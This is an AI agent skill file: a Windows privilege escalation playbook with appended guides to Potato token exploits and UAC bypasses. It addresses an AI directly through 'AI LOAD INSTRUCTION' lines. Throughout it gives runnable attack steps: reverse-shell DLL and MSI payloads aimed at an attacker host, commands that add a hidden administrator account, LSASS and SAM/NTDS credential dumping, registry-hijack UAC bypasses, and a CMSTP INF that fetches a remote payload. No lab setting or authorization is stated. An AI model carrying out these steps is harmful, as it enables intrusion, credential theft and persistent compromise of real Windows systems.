---
name: hack-windows-privilege-escalation
description: >-
  Windows local privilege escalation playbook. Use when you have low-privilege shell access on Windows and need to escalate via token abuse, Potato exploits, service misconfigurations, DLL hijacking, UAC bypass, or registry autoruns.
---

# SKILL: Windows Local Privilege Escalation — Expert Attack Playbook

> **AI LOAD INSTRUCTION**: Expert Windows privesc techniques. Covers token manipulation, Potato family, service misconfigurations, DLL hijacking, AlwaysInstallElevated, scheduled task abuse, registry autoruns, and named pipe impersonation. Base models miss nuanced privilege prerequisites and OS-version-specific constraints.

## 0. RELATED ROUTING

Before going deep, consider loading:

- [windows-lateral-movement](hack-windows-lateral-movement.md) after escalation for pivoting to other hosts
- [windows-av-evasion](hack-windows-av-evasion.md) when AV/EDR blocks your privesc tools
- [active-directory-kerberos-attacks](hack-active-directory-kerberos-attacks.md) when the host is domain-joined and you need AD-level escalation
- [active-directory-acl-abuse](hack-active-directory-acl-abuse.md) for domain privilege escalation via ACL misconfigurations

### Advanced Reference

Also load [TOKEN_POTATO_TRICKS.md](./TOKEN_POTATO_TRICKS.md) when you need:
- Detailed Potato family comparison (JuicyPotato → GodPotato evolution)
- OS-version-specific exploit selection
- Required privileges and protocol details per variant

Also load [UAC_BYPASS_METHODS.md](./UAC_BYPASS_METHODS.md) when you need:
- UAC bypass technique matrix (fodhelper, eventvwr, sdclt, etc.)
- Auto-elevate binary abuse
- Mock trusted directory tricks

---

## 1. ENUMERATION CHECKLIST

### System Context

```cmd
whoami /all                        & REM Current user, groups, privileges
systeminfo                         & REM OS version, hotfixes, architecture
hostname                           & REM Machine name
net user %USERNAME%                & REM Group memberships
```

### Token Privileges (Critical)

```cmd
whoami /priv
```

| Privilege | Escalation Path |
|---|---|
| `SeImpersonatePrivilege` | Potato family exploits (§2) |
| `SeAssignPrimaryTokenPrivilege` | Token manipulation, Potato variants |
| `SeDebugPrivilege` | Dump LSASS, inject into SYSTEM processes |
| `SeBackupPrivilege` | Read any file (SAM/SYSTEM/NTDS.dit) |
| `SeRestorePrivilege` | Write any file (DLL hijack, service binary) |
| `SeTakeOwnershipPrivilege` | Take ownership of any object |
| `SeLoadDriverPrivilege` | Load vulnerable kernel driver → kernel exploit |

### Services & Scheduled Tasks

```cmd
sc query state= all                & REM All services
wmic service get name,displayname,pathname,startmode | findstr /i "auto"
schtasks /query /fo LIST /v        & REM Verbose scheduled task list
```

### Installed Software & Patches

```cmd
wmic product get name,version
wmic qfe list                      & REM Installed patches
```

### Network & Credentials

```cmd
netstat -ano                       & REM Listening ports + PIDs
cmdkey /list                       & REM Stored credentials
dir C:\Users\*\AppData\Local\Microsoft\Credentials\*
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\Currentversion\Winlogon" 2>nul
```

---

## 2. TOKEN MANIPULATION & POTATO EXPLOITS

### SeImpersonatePrivilege Abuse

Service accounts (IIS AppPool, MSSQL, etc.) typically hold `SeImpersonatePrivilege`. This enables impersonation of any token presented to you.

| Tool | OS Support | Protocol | Notes |
|---|---|---|---|
| **JuicyPotato** | Win7–Server2016 | COM/DCOM | Requires valid CLSID; patched on Server2019+ |
| **RoguePotato** | Server2019+ | OXID resolver redirect | Needs controlled machine on port 135 |
| **PrintSpoofer** | Win10/Server2016-2019 | Named pipe via Print Spooler | Simple, fast; Spooler must run |
| **SweetPotato** | Broad | COM + Print + EFS | Combines multiple techniques |
| **GodPotato** | Win8–Server2022 | DCOM RPCSS | Works on latest patched systems |

```cmd
# PrintSpoofer (simplest for modern systems)
PrintSpoofer64.exe -i -c "cmd /c whoami"

# GodPotato (broadest compatibility)
GodPotato.exe -cmd "cmd /c net user hacker P@ss123 /add && net localgroup administrators hacker /add"

# JuicyPotato (legacy systems)
JuicyPotato.exe -l 1337 -p c:\windows\system32\cmd.exe -a "/c whoami" -t * -c {CLSID}
```

### SeDebugPrivilege Abuse

```powershell
# Dump LSASS (if SeDebugPrivilege is enabled)
procdump -ma lsass.exe lsass.dmp

# Or migrate into a SYSTEM process
# Meterpreter: migrate to winlogon.exe / services.exe
```

---

## 3. SERVICE MISCONFIGURATIONS

### Unquoted Service Paths

```cmd
# Find unquoted paths with spaces
wmic service get name,pathname,startmode | findstr /i /v "C:\Windows\\" | findstr /i /v """
```

If path is `C:\Program Files\My App\service.exe`, Windows tries:
1. `C:\Program.exe`
2. `C:\Program Files\My.exe`
3. `C:\Program Files\My App\service.exe`

Place malicious binary at first writable location.

### Weak Service Permissions

```cmd
# Check service ACL with accesschk (Sysinternals)
accesschk64.exe -wuvc * /accepteula
# Look for: SERVICE_CHANGE_CONFIG, SERVICE_ALL_ACCESS
```

```cmd
# Reconfigure service to run attacker binary
sc config vuln_svc binpath= "C:\temp\rev.exe"
sc stop vuln_svc
sc start vuln_svc
```

### Writable Service Binaries

```cmd
# Check if current user can write to the service binary path
icacls "C:\Program Files\VulnApp\service.exe"
# (F) = Full, (M) = Modify, (W) = Write → replace binary
```

---

## 4. DLL HIJACKING

### DLL Search Order (Standard)

1. Directory of the executable
2. `C:\Windows\System32`
3. `C:\Windows\System`
4. `C:\Windows`
5. Current directory
6. Directories in `%PATH%`

### Exploitation

```cmd
# Find missing DLLs (use Process Monitor)
# Filter: Result=NAME NOT FOUND, Path ends with .dll

# Compile malicious DLL
# msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER LPORT=4444 -f dll > evil.dll

# Place in writable directory that comes before the real DLL location
```

### Known Phantom DLL Targets

| Application | Missing DLL | Drop Location |
|---|---|---|
| Various .NET apps | `profapi.dll` | Application directory |
| Windows services | `wlbsctrl.dll` | `%PATH%` writable dir |
| Third-party updaters | `VERSION.dll` | Application directory |

---

## 5. ALWAYSINSTALLELEVATED

```cmd
# Check both registry keys — BOTH must be set to 1
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

```cmd
# Generate MSI payload
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER LPORT=4444 -f msi > evil.msi
msiexec /quiet /qn /i evil.msi
```

---

## 6. SCHEDULED TASK ABUSE

```cmd
# Enumerate tasks with writable scripts or missing binaries
schtasks /query /fo LIST /v | findstr /i "Task To Run\|Run As User\|Schedule Type"

# Check permissions on task binary
icacls "C:\path\to\task\binary.exe"

# If writable: replace binary, wait for task execution
# If missing: place your binary at the expected path
```

### Scheduled Task via PowerShell

```powershell
# If you can create tasks (unlikely from low priv, useful post-UAC-bypass)
$action = New-ScheduledTaskAction -Execute "C:\temp\rev.exe"
$trigger = New-ScheduledTaskTrigger -AtLogon
Register-ScheduledTask -TaskName "Updater" -Action $action -Trigger $trigger -User "SYSTEM"
```

---

## 7. REGISTRY AUTORUNS

```cmd
# Check writable autorun locations
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run
reg query HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce

# Check permissions with accesschk
accesschk64.exe -wvu "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" /accepteula
```

If an autorun entry points to a writable path → replace binary or inject new entry.

---

## 8. NAMED PIPE IMPERSONATION

```powershell
# Service account creates a named pipe, tricks a SYSTEM process into connecting
# The connecting client's token is then impersonated

# PrintSpoofer leverages this with the Print Spooler:
PrintSpoofer64.exe -i -c powershell.exe
```

Custom named pipe server (requires SeImpersonatePrivilege):
```powershell
# Create pipe → coerce SYSTEM connection → ImpersonateNamedPipeClient() → SYSTEM token
```

---

## 9. AUTOMATED TOOLS

| Tool | Purpose | Command |
|---|---|---|
| **winPEAS** | Comprehensive Windows enumeration | `winPEASx64.exe` |
| **PowerUp** | Service/DLL/registry misconfig checks | `Invoke-AllChecks` |
| **Seatbelt** | Security-focused host survey | `Seatbelt.exe -group=all` |
| **SharpUp** | C# port of PowerUp checks | `SharpUp.exe audit` |
| **PrivescCheck** | PowerShell privesc checker | `Invoke-PrivescCheck` |
| **BeRoot** | Common misconfig finder | `beRoot.exe` |

---

## 10. PRIVILEGE ESCALATION DECISION TREE

```
Low-privilege shell on Windows
│
├── whoami /priv → SeImpersonatePrivilege?
│   ├── Yes → Potato family (§2)
│   │   ├── Server2019+/Win11 → GodPotato or PrintSpoofer
│   │   ├── Server2016/Win10 → PrintSpoofer or SweetPotato
│   │   └── Older → JuicyPotato (need CLSID)
│   └── SeDebugPrivilege? → LSASS dump / process injection
│
├── Service misconfigurations?
│   ├── Unquoted path with spaces + writable dir? → binary plant (§3)
│   ├── SERVICE_CHANGE_CONFIG on service? → reconfigure binpath (§3)
│   └── Writable service binary? → replace executable (§3)
│
├── DLL hijacking opportunity?
│   ├── Missing DLL in search path? → plant malicious DLL (§4)
│   └── Writable directory in %PATH%? → DLL plant (§4)
│
├── AlwaysInstallElevated set?
│   └── Both HKLM+HKCU = 1 → MSI payload (§5)
│
├── Scheduled task abuse?
│   ├── Task runs as SYSTEM with writable binary? → replace (§6)
│   └── Task references missing binary? → plant binary (§6)
│
├── Registry autorun writable?
│   └── Writable binary path → replace on next login/reboot (§7)
│
├── UAC bypass needed? (medium integrity → high integrity)
│   └── Load UAC_BYPASS_METHODS.md
│
├── Stored credentials?
│   ├── cmdkey /list → runas /savecred
│   ├── Autologon in registry? → plaintext creds
│   └── WiFi passwords, browser creds, DPAPI
│
└── None of the above?
    ├── Run winPEAS for comprehensive scan
    ├── Check internal services (netstat -ano)
    ├── Look for sensitive files (unattend.xml, web.config, *.config)
    └── Check for kernel exploits (systeminfo → Windows Exploit Suggester)
```


---

## 附: TOKEN_POTATO_TRICKS.md

# Token Manipulation & Potato Family Detailed Comparison

> **AI LOAD INSTRUCTION**: Load this for in-depth Potato exploit selection, token privilege prerequisites, OS-version matrices, and protocol-level details. Assumes the main [SKILL.md](./SKILL.md) is already loaded for general Windows privesc flow.

---

## 1. TOKEN PRIVILEGE PRIMER

### Privilege → Attack Mapping

| Token Privilege | Attack Vector | Tools |
|---|---|---|
| `SeImpersonatePrivilege` | Impersonate any token presented to you → Potato exploits | All Potato variants |
| `SeAssignPrimaryTokenPrivilege` | Assign token to new process → create SYSTEM process | TokenManipulation, Potato variants |
| `SeDebugPrivilege` | Open any process → inject/dump SYSTEM processes | Mimikatz, procdump |
| `SeBackupPrivilege` | Read any file ignoring DACL → extract SAM/SYSTEM/NTDS | reg save, robocopy /b |
| `SeRestorePrivilege` | Write any file ignoring DACL → DLL hijack, service binary | copy/move to restricted paths |
| `SeTakeOwnershipPrivilege` | Take ownership of any securable object | takeown, icacls |
| `SeLoadDriverPrivilege` | Load kernel driver → kernel-level exploit | Capcom.sys exploit chain |
| `SeManageVolumePrivilege` | Volume operations → arbitrary file read/write | Exploit via Volume Shadow Copy |

### How Token Impersonation Works

```
1. Attacker (service account) creates a named pipe / COM server
2. SYSTEM-level process connects (coerced or naturally)
3. Attacker calls ImpersonateNamedPipeClient() or similar
4. Attacker's thread now runs with SYSTEM token
5. Use CreateProcessWithTokenW() to spawn SYSTEM shell
```

---

## 2. POTATO FAMILY EVOLUTION

### Timeline & Motivation

```
2016: Hot Potato     — NBNS spoofing + WPAD + NTLM relay (patched)
2018: JuicyPotato    — COM/DCOM activation with custom CLSID
2019: RoguePotato    — OXID resolver redirect for Server2019
2020: PrintSpoofer   — Named pipe via Print Spooler service
2021: SweetPotato    — Combines multiple coercion techniques
2022: GodPotato      — DCOM RPCSS direct, broad OS support
2023: EfsPotato      — EFS RPC named pipe token capture
```

---

## 3. DETAILED COMPARISON MATRIX

| Feature | JuicyPotato | RoguePotato | PrintSpoofer | SweetPotato | GodPotato | EfsPotato |
|---|---|---|---|---|---|---|
| **Required Priv** | SeImpersonate/SeAssignPrimary | SeImpersonate | SeImpersonate | SeImpersonate | SeImpersonate | SeImpersonate |
| **Win7** | Yes | No | No | Partial | No | No |
| **Win8/8.1** | Yes | No | No | Partial | Yes | No |
| **Win10 (1809-)** | Yes | No | Yes | Yes | Yes | Yes |
| **Win10 (1903+)** | No (patched) | Yes | Yes | Yes | Yes | Yes |
| **Win11** | No | Yes | Yes | Yes | Yes | Yes |
| **Server 2012/R2** | Yes | No | No | Partial | Yes | No |
| **Server 2016** | Yes | No | Yes | Yes | Yes | Yes |
| **Server 2019** | No (patched) | Yes | Yes | Yes | Yes | Yes |
| **Server 2022** | No | Yes | Yes | Yes | Yes | Yes |
| **Protocol** | DCOM (CLSID) | OXID redirect | Named Pipe (Spooler) | COM + Spooler + EFS | DCOM RPCSS | EFS RPC |
| **External Req** | Valid CLSID list | Port 135 redirect | Print Spooler running | None specific | None | EFS service |
| **Detection Risk** | Medium | Medium-High | Low | Low-Medium | Low | Low |
| **Complexity** | Need CLSID | Need network redirect | Simple | Simple | Simple | Simple |

---

## 4. TOOL USAGE — COMMAND REFERENCE

### JuicyPotato

```cmd
# List valid CLSIDs for the OS version (from juicy-potato GitHub)
# https://github.com/ohpe/juicy-potato/tree/master/CLSID

JuicyPotato.exe -l 1337 -p c:\windows\system32\cmd.exe -a "/c whoami > C:\temp\out.txt" -t * -c {CLSID}

# Common CLSIDs:
# {4991d34b-80a1-4291-83b6-3328366b9097}  Windows 10
# {e60687f7-01a1-40aa-86ac-db1cbf673334}  Server 2016
```

### RoguePotato

```cmd
# On attacker machine: redirect OXID resolution (port 135)
socat tcp-listen:135,reuseaddr,fork tcp:TARGET:9999

# On target:
RoguePotato.exe -r ATTACKER_IP -l 9999 -e "cmd.exe /c whoami"
```

### PrintSpoofer

```cmd
# Interactive SYSTEM shell
PrintSpoofer64.exe -i -c cmd.exe

# Execute command as SYSTEM
PrintSpoofer64.exe -c "cmd /c net user hacker P@ss! /add"

# Works from a service context (IIS, MSSQL)
```

### SweetPotato

```cmd
# Auto-selects best technique
SweetPotato.exe -e EfsRpc -p C:\temp\rev.exe
SweetPotato.exe -e PrintSpoofer -p cmd.exe -a "/c whoami"

# Techniques: WinRM, EfsRpc, PrintSpoofer
```

### GodPotato

```cmd
# Broadest modern compatibility
GodPotato.exe -cmd "cmd /c whoami"
GodPotato.exe -cmd "cmd /c net localgroup administrators hacker /add"

# .NET version requirements: .NET 2.0 / 3.5 / 4.x variants available
```

---

## 5. SeBackupPrivilege EXPLOITATION

```cmd
# Method 1: Registry hive extraction
reg save HKLM\SAM C:\temp\SAM
reg save HKLM\SYSTEM C:\temp\SYSTEM
reg save HKLM\SECURITY C:\temp\SECURITY
# Transfer to attacker → secretsdump.py -sam SAM -system SYSTEM -security SECURITY LOCAL

# Method 2: robocopy with backup flag
robocopy /b C:\Windows\NTDS C:\temp ntds.dit
# Then extract with secretsdump
```

### PowerShell Approach

```powershell
# Import required DLL methods for backup privilege
# Set-SeBackupPrivilege then copy NTDS.dit
Import-Module .\SeBackupPrivilegeUtils.dll
Import-Module .\SeBackupPrivilegeCmdLets.dll
Set-SeBackupPrivilege
Copy-FileSeBackupPrivilege "C:\Windows\NTDS\ntds.dit" "C:\temp\ntds.dit"
```

---

## 6. SeLoadDriverPrivilege EXPLOITATION

```
1. Compile or obtain a vulnerable signed driver (e.g., Capcom.sys)
2. Create registry key: HKCU\System\CurrentControlSet\MyDriver
   - Set ImagePath to \\?\C:\temp\Capcom.sys
   - Set Type to 1
3. Call NtLoadDriver() to load the driver
4. Exploit the vulnerable driver for kernel code execution
5. Use kernel access to steal SYSTEM token
```

```cmd
# Using EoPLoadDriver
EoPLoadDriver.exe System\CurrentControlSet\MyDriver C:\temp\Capcom.sys
# Then use ExploitCapcom.exe to execute command as SYSTEM
ExploitCapcom.exe cmd.exe
```

---

## 7. POTATO SELECTION DECISION TREE

```
Have SeImpersonatePrivilege?
│
├── What OS version?
│   │
│   ├── Windows 7 / Server 2008R2
│   │   └── JuicyPotato (find valid CLSID for this OS)
│   │
│   ├── Windows 8/8.1 / Server 2012/2012R2
│   │   ├── JuicyPotato (first choice)
│   │   └── GodPotato (if JP fails)
│   │
│   ├── Windows 10 (1607-1809) / Server 2016
│   │   ├── PrintSpoofer (if Spooler runs)
│   │   ├── JuicyPotato (find CLSID)
│   │   └── GodPotato
│   │
│   ├── Windows 10 (1903+) / Server 2019
│   │   ├── PrintSpoofer (if Spooler runs)
│   │   ├── GodPotato (recommended)
│   │   ├── RoguePotato (if you control port 135 redirect)
│   │   └── SweetPotato (auto-selection)
│   │
│   └── Windows 11 / Server 2022
│       ├── GodPotato (recommended — broadest compat)
│       ├── PrintSpoofer (if Spooler runs)
│       └── SweetPotato (fallback)
│
├── Print Spooler service running?
│   ├── Yes → PrintSpoofer (fastest, cleanest)
│   └── No → GodPotato or RoguePotato
│
└── All fail?
    ├── Check if EFS service runs → EfsPotato
    ├── Try SweetPotato (rotates techniques)
    └── Consider named pipe impersonation manually
```


---

## 附: UAC_BYPASS_METHODS.md

# UAC Bypass Techniques Matrix

> **AI LOAD INSTRUCTION**: Load this for UAC bypass technique selection, auto-elevate binary abuse, and mock trusted directory tricks. Assumes the main [SKILL.md](./SKILL.md) is already loaded for general Windows privesc flow. UAC bypass takes you from medium integrity → high integrity (local admin).

---

## 1. UAC FUNDAMENTALS

### Integrity Levels

| Level | Token | Access |
|---|---|---|
| **Low** | Restricted | Sandboxed (browser, etc.) |
| **Medium** | Standard user token | Default for admin users with UAC |
| **High** | Elevated admin token | Full local admin (post-UAC-consent) |
| **System** | NT AUTHORITY\SYSTEM | Highest OS-level access |

### UAC Settings (ConsentPromptBehaviorAdmin)

```cmd
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v ConsentPromptBehaviorAdmin
```

| Value | Meaning | Bypass Possible? |
|---|---|---|
| 0 | Elevate without prompting | No bypass needed |
| 1 | Prompt for credentials on secure desktop | Difficult |
| 2 | Prompt for consent on secure desktop | Difficult |
| 3 | Prompt for credentials | Possible |
| 4 | Prompt for consent | Possible |
| **5** | **Prompt for consent for non-Windows binaries (default)** | **Yes — auto-elevate abuse** |

**Key insight**: At the default setting (5), Microsoft-signed binaries with `autoElevate=true` in their manifest run elevated without prompting.

---

## 2. UAC BYPASS TECHNIQUE MATRIX

| # | Technique | Binary Abused | Method | Win10 | Win11 | Detection Risk |
|---|---|---|---|---|---|---|
| 1 | **fodhelper** | `fodhelper.exe` | Registry key hijack | Yes | Patched (recent) | Medium |
| 2 | **eventvwr** | `eventvwr.exe` | Registry `mscfile` shell\open | Yes | Partial | Medium |
| 3 | **computerdefaults** | `computerdefaults.exe` | Registry `ms-settings` delegation | Yes | Partial | Medium |
| 4 | **sdclt** | `sdclt.exe` | App paths + isolation aware | Yes | Partial | Low |
| 5 | **DiskCleanup** | `cleanmgr.exe` / schtask | Environment variable (TEMP path) | Yes | Yes | Low |
| 6 | **Mock Trusted Dir** | Various auto-elevate EXEs | Fake `C:\Windows \System32\` path | Yes | Yes | Low |
| 7 | **CMSTP** | `cmstp.exe` | INF file with command execution | Yes | Yes | Medium |
| 8 | **WSReset** | `wsreset.exe` | Registry `ms-settings` delegation | Yes | Yes | Low |
| 9 | **SilentCleanup** | Scheduled Task | Environment variable DLL hijack | Yes | Partial | Low |

---

## 3. DETAILED BYPASS TECHNIQUES

### 3.1 fodhelper.exe Bypass

`fodhelper.exe` auto-elevates and checks `HKCU:\Software\Classes\ms-settings\Shell\Open\command` before launching.

```powershell
# Set registry key to hijack execution
New-Item -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Force
New-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "(default)" -Value "cmd.exe /c start C:\temp\rev.exe" -Force
New-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "DelegateExecute" -Value "" -Force

# Trigger
Start-Process "C:\Windows\System32\fodhelper.exe" -WindowStyle Hidden

# Cleanup
Remove-Item -Path "HKCU:\Software\Classes\ms-settings" -Recurse -Force
```

### 3.2 eventvwr.exe Bypass

`eventvwr.exe` queries `HKCU:\Software\Classes\mscfile\shell\open\command` first.

```powershell
New-Item -Path "HKCU:\Software\Classes\mscfile\shell\open\command" -Force
Set-ItemProperty -Path "HKCU:\Software\Classes\mscfile\shell\open\command" -Name "(default)" -Value "cmd.exe /c C:\temp\rev.exe"

Start-Process "C:\Windows\System32\eventvwr.exe"

Remove-Item -Path "HKCU:\Software\Classes\mscfile" -Recurse -Force
```

### 3.3 computerdefaults.exe Bypass

```powershell
New-Item -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Force
Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "(default)" -Value "cmd.exe /c C:\temp\rev.exe"
New-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "DelegateExecute" -Value "" -Force

Start-Process "C:\Windows\System32\computerdefaults.exe"

Remove-Item -Path "HKCU:\Software\Classes\ms-settings" -Recurse -Force
```

### 3.4 sdclt.exe Bypass

```powershell
# sdclt.exe checks App Paths in HKCU
New-Item -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\App Paths\control.exe" -Force
Set-ItemProperty -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\App Paths\control.exe" -Name "(default)" -Value "cmd.exe"
Set-ItemProperty -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\App Paths\control.exe" -Name "Path" -Value "/c C:\temp\rev.exe"

Start-Process "C:\Windows\System32\sdclt.exe"

Remove-Item -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\App Paths\control.exe" -Recurse -Force
```

### 3.5 DiskCleanup / SilentCleanup Bypass

The SilentCleanup scheduled task runs `cleanmgr.exe` with highest privileges and inherits the user's environment.

```cmd
# Set %TEMP% or %WINDIR% to controlled path
set __COMPAT_LAYER=RunAsInvoker
reg add "HKCU\Environment" /v "windir" /d "cmd.exe /c C:\temp\rev.exe &" /f

# Trigger the scheduled task
schtasks /run /tn \Microsoft\Windows\DiskCleanup\SilentCleanup /I

# Cleanup
reg delete "HKCU\Environment" /v "windir" /f
```

### 3.6 Mock Trusted Directory Bypass

Windows path-based trust check has a flaw: trailing spaces in directory names.

```cmd
# Create mock directory (note trailing space in "Windows ")
mkdir "C:\Windows \System32"

# Copy auto-elevate binary to fake path
copy C:\Windows\System32\fodhelper.exe "C:\Windows \System32\fodhelper.exe"

# Place malicious DLL in mock directory (DLL hijacking during auto-elevate)
# The binary loads from its directory first, bypassing real System32
copy C:\temp\propsys.dll "C:\Windows \System32\propsys.dll"

# Execute — auto-elevates (path passes trust check) and loads our DLL
"C:\Windows \System32\fodhelper.exe"
```

### 3.7 CMSTP.exe Bypass

```ini
; Save as evil.inf
[version]
Signature=$chicago$
AdvancedINF=2.5

[DefaultInstall_SingleUser]
UnRegisterOCXs=UnRegisterOCXSection

[UnRegisterOCXSection]
%11%\scrobj.dll,NI,http://ATTACKER/sct_payload.sct

[Strings]
AppAct = "SOFTWARE\Microsoft\Connection Manager"
ServiceName="Updater"
ShortSvcName="Updater"
```

```cmd
# Execute (auto-elevates via COM interface)
cmstp.exe /s /ns C:\temp\evil.inf
```

### 3.8 WSReset.exe Bypass

```powershell
New-Item -Path "HKCU:\Software\Classes\AppX82a6gwre4fdg3bt635ber5p5gdqk2gm93\Shell\open\command" -Force
Set-ItemProperty -Path "HKCU:\Software\Classes\AppX82a6gwre4fdg3bt635ber5p5gdqk2gm93\Shell\open\command" -Name "(default)" -Value "cmd.exe /c C:\temp\rev.exe"
New-ItemProperty -Path "HKCU:\Software\Classes\AppX82a6gwre4fdg3bt635ber5p5gdqk2gm93\Shell\open\command" -Name "DelegateExecute" -Value "" -Force

Start-Process "C:\Windows\System32\wsreset.exe"
```

---

## 4. UACME TOOL REFERENCE

[UACME](https://github.com/hfiref0x/UACME) implements 70+ bypass methods.

```cmd
# Akagi64.exe <method_number> <command>
Akagi64.exe 23 cmd.exe        & REM Method 23: sdclt bypass
Akagi64.exe 33 cmd.exe        & REM Method 33: fodhelper bypass
Akagi64.exe 34 cmd.exe        & REM Method 34: computerdefaults
Akagi64.exe 61 cmd.exe        & REM Method 61: wsreset bypass
```

---

## 5. UAC BYPASS DECISION TREE

```
Need high integrity from medium integrity?
│
├── Check UAC level
│   ├── ConsentPromptBehaviorAdmin = 0 → no bypass needed
│   └── Default (5) → auto-elevate abuse possible
│
├── Windows 10 (any build)?
│   ├── Try fodhelper (simplest, most reliable)
│   ├── If patched → wsreset or computerdefaults
│   ├── If those fail → mock trusted directory + DLL hijack
│   └── DiskCleanup / SilentCleanup (environment variable)
│
├── Windows 11?
│   ├── wsreset (still works on many builds)
│   ├── Mock trusted directory (reliable)
│   ├── CMSTP (if .inf execution allowed)
│   └── DiskCleanup / SilentCleanup
│
├── Defender/EDR blocking registry writes?
│   ├── Mock trusted directory (no registry needed)
│   └── CMSTP with remote .sct payload
│
└── All auto-elevate bypasses fail?
    ├── Check for vulnerable third-party services (runs elevated)
    ├── Exploit SeImpersonate if available (skip UAC entirely)
    └── Look for scheduled tasks running as admin
```
